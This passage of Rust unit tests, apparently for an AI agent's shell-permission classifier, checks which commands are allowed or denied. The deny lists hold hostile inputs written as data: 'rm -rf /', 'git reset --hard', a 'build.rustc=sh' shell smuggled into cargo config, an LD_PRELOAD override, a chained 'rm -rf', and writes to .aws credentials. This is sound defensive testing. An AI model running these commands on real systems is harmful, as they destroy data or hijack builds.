                "expected fail-closed deny for: {cmd:?}"
            );
        }
        let oversized = format!("ls {}", "a".repeat(MAX_COMMAND_BYTES));
        assert!(!is_provably_read_only_shell_command(&oversized));
    }

    #[test]
    fn workspace_scoped_classifier_allows_safe_and_rejects_escape_or_destructive() {
        let ws = Path::new("/work/repo");
        for cmd in [
            "which imp gcloud",
            "mkdir -p src/new_mod",
            "touch src/new_mod/mod.rs",
            "cp -n README.md specs/README.md",
            "git add src/lib.rs",
            "cargo test -p my_crate --lib",
            "cargo clippy --all-targets -- -D warnings",
            "cargo check --manifest-path /work/repo/sub/Cargo.toml",
            "rustfmt --check src/lib.rs",
            "tsc --noEmit -p tsconfig.json",
            "go test ./...",
            "npm test",
            "npm run lint",
            "pytest -q tests/test_ok.py::test_one",
        ] {
            assert!(
                is_workspace_scoped_non_destructive_shell_command(cmd, None, ws),
                "expected workspace allow for: {cmd:?}"
            );
        }
        for cmd in [
            "rm -rf src",
            "rm src/lib.rs",
            "mv src/a src/b",
            "chmod 755 src/a",
            "cp -f a b",
            "mkdir ../escape",
            "touch /tmp/outside",
            "touch ~/outside",
            "touch .env",
            "git add -f .env",
            "git add ../other",
            "git push origin main",
            "git reset --hard",
            "cargo publish",
            "cargo install ripgrep",
            "cargo test --config build.rustc='sh'",
            "cargo test --bin --config=build.rustc=sh",
            "cargo test -p --config=build.rustc=sh",
            "cargo check --manifest-path /etc/Cargo.toml",
            "cargo check --target-dir ../out",
            "npm publish",
            "npm install evil",
            "npm run arbitrary",
            "curl https://example.com",
            "mkdir ok && rm -rf src",
            "touch ok > out",
        ] {
            assert!(
                !is_workspace_scoped_non_destructive_shell_command(cmd, None, ws),
                "expected workspace deny for: {cmd:?}"
            );
        }
        // Outside cwd, relative workspace root, and `/` root all fail closed.
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("/tmp")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("../other")),
            ws
        ));
        assert!(is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            Some(Path::new("sub")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            None,
            Path::new("relative/ws")
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch a.txt",
            None,
            Path::new("/")
        ));
        // Joining a non-sensitive relative name onto `cwd` must still reject sensitive subpaths.
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch credentials",
            Some(Path::new("/work/repo/.aws")),
            ws
        ));
        assert!(!is_workspace_scoped_non_destructive_shell_command(
            "touch foo/../credentials",
            Some(Path::new(".aws")),
            ws
        ));
    }

    #[test]
    fn classify_shell_permission_rejects_ambiguous_env_mcp_and_background() {
        assert_eq!(
            classify_shell_permission(
                "run_command",
                None,
                &json!({ "CommandLine": "which imp gcloud", "Cwd": "/work/repo", "SafeToAutoRun": false })
            ),
            ShellPermissionMatch::Shell(ShellInvocation {
                command: "which imp gcloud".into(),
                cwd: Some("/work/repo".into()),
            })
        );
        assert_eq!(
            classify_shell_permission(
                "which imp gcloud",
                None,
                &json!({ "command": "which imp gcloud" })
            ),
            ShellPermissionMatch::Shell(ShellInvocation {
                command: "which imp gcloud".into(),
                cwd: None,
            })
        );
        // Env override, conflicting command keys, background, empty, MCP scope, redacted -> unparseable.
        for bad in [
            json!({}),
            json!({ "command": "ls", "env": { "LD_PRELOAD": "/tmp/x.so" } }),
            json!({ "command": "ls", "cmd": "rm -rf /" }),
            json!({ "command": "ls", "run_in_background": true }),
            json!({ "command": "ls", "Blocking": false }),
            json!({ "command": "ls", "script": "rm -rf /" }),
            json!({ "command": format!("ls {REDACTED}") }),
            json!({ "command": ["ls"] }),
        ] {
            assert_eq!(
                classify_shell_permission("Bash", None, &bad),
                ShellPermissionMatch::ShellUnparseable,
                "bad={bad}"
            );
        }
        assert_eq!(
            classify_shell_permission("Bash", Some("mcp:swarm"), &json!({ "command": "ls" })),
            ShellPermissionMatch::ShellUnparseable
        );
        assert_eq!(
            classify_shell_permission("deploy_prod", None, &json!({ "command": "ls" })),
            ShellPermissionMatch::NotShell
        );
        assert_eq!(
            classify_shell_permission("edit_file", None, &json!({ "path": "a.rs" })),
            ShellPermissionMatch::NotShell
        );
    }
}
